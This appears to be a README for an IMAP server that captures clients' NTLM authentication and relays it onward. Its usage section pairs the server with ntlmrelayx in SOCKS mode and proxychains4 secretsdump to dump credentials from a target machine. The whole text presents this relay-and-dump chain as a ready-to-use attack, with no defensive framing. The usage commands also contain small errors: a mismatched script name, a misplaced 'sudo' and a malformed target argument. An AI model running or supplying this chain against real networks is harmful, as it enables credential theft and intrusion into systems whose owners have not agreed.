imap_relay.py implements an asynchronous, minimal IMAP server that requires TLS and relays NTLM authentication to a local backend.

Key details:

    Listens on 0.0.0.0:143 using an SSL/TLS server.
    Advertises AUTH=NTLM and STARTTLS capabilities.
    Performs STARTTLS upgrades and rejects plaintext authentication.
    Supports a two-step NTLM SASL exchange:
        Sends the client’s NTLM Type 1 token to a raw relay at 127.0.0.1:6666.
        Relays the Type 3 token and reports success or rejection.
    Uses a simple length-prefixed binary protocol (2-byte length + payload) with backend connection/read timeouts.
    Supports basic IMAP commands: CAPABILITY, STARTTLS, AUTHENTICATE, NOOP, and LOGOUT.
    Rejects LOGIN and unsupported commands.
    Includes detailed debug logging and handles disconnects, TLS errors, cancellation, and backend failures.


The server can be configured with command-line options or environment variables:

    imap_relay.py --host 0.0.0.0 --port 143 \
      --relay-host 127.0.0.1 --relay-port 6666 \
      --cert server.crt --key server.key --log-level INFO


Example Usage:
Terminal 1 
sudo python3 relay.py

Terminal 2 sudo python3 
ntlmrelayx.py -t <protocol>://<target-ip> -debug -smb2support -socks -socks-address 127.0.0.1 -socks-port 1080

Terminal 3 
proxychains4 secretsdump.py domain/username@>target-ip> -no-pass
